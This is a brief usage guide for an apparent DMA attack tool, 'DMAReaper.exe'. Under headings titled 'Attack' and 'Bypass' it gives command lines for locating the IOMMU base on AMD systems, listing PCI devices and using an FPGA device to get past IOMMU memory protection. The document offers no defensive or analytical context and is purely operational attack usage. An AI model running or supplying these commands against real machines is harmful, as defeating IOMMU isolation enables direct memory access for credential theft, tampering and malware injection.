# Instructions for DMA

## how to get iommu base
```
DMAReaper.exe -c amd -d fpga -min 0x0 -max 0x10000000
```

## list pci devices
```
DMAReaper.exe -c amd -d fpga -l <iommu_base>
```

## Attack
```
DMAReaper.exe -c amd -d fpga -a <iommu_base>:<device_number>
```

## Bypass
```
DMAReaper.exe -c amd -b 0xFEB80000:0x020B
```
